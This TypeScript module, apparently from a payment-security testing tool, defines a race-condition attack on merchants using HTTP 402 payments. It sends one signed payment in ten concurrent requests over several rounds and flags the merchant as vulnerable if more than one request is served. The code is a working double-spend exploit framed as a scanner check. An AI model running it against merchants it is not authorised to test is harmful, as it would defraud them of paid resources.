import { defineAttack, outcome, type Evidence } from "../../core/types.js";
import { v1PaymentScheme } from "../scheme/v1-scheme.js";

/** Enough overlap to hit a check-then-record window without hammering the target. */
const CONCURRENCY = 10;
/**
 * A race window is probabilistic: one clean round proves little. Each round uses a fresh
 * payment, and the attack stops at the first round that leaks.
 */
const ROUNDS = 3;

interface Round {
  readonly round: number;
  readonly reference: string;
  readonly statuses: readonly number[];
  readonly served: number;
}

const asEvidence = (rounds: readonly Round[]): Evidence[] =>
  rounds.map((r) => ({ label: `round-${r.round}`, data: r }));

export default defineAttack({
  id: "merchant-race",
  title: "Concurrent requests with one payment",
  category: "merchant",
  severity: "critical",
  tags: ["merchant", "payment", "race"],
  description:
    `Fires ${CONCURRENCY} requests at once with the same signed payment, up to ${ROUNDS} times ` +
    "with a fresh payment each time. A merchant that checks whether a payment is unused and " +
    "records it in two separate steps serves several of them; an atomic check-and-record " +
    "serves exactly one in every round.",

  async run({ target, signal, log, scheme = v1PaymentScheme }) {
    const rounds: Round[] = [];

    for (let n = 1; n <= ROUNDS; n += 1) {
      const challenge = await scheme.fetchChallenge(target, signal);
      if (!challenge.requirement) {
        return outcome.inconclusive(
          `resource did not answer 402 with a payment requirement (status ${challenge.status})`,
          [
            ...asEvidence(rounds),
            { label: "challenge", data: { status: challenge.status, body: challenge.body } },
          ],
        );
      }

      const { header, reference } = await scheme.buildValid(challenge.requirement);
      const replies = await Promise.all(
        Array.from({ length: CONCURRENCY }, () => scheme.send(target, header, signal)),
      );
      const statuses = replies.map((r) => r.status);
      const served = statuses.filter((s) => s >= 200 && s < 300).length;
      rounds.push({ round: n, reference, statuses, served });
      log.debug(`race round ${n}/${ROUNDS}: ${served} of ${CONCURRENCY} served`);

      if (served > 1) {
        return outcome.vulnerable(
          `round ${n}: ${served} of ${CONCURRENCY} concurrent requests with one payment were served`,
          asEvidence(rounds),
        );
      }
      if (served === 0) {
        return outcome.inconclusive(
          `round ${n}: the payment was never accepted (statuses: ${[...new Set(statuses)].join(", ")}); the race cannot be judged`,
          asEvidence(rounds),
        );
      }
    }

    return outcome.resilient(
      `exactly 1 of ${CONCURRENCY} concurrent requests was served in each of ${ROUNDS} rounds`,
      asEvidence(rounds),
    );
  },
});
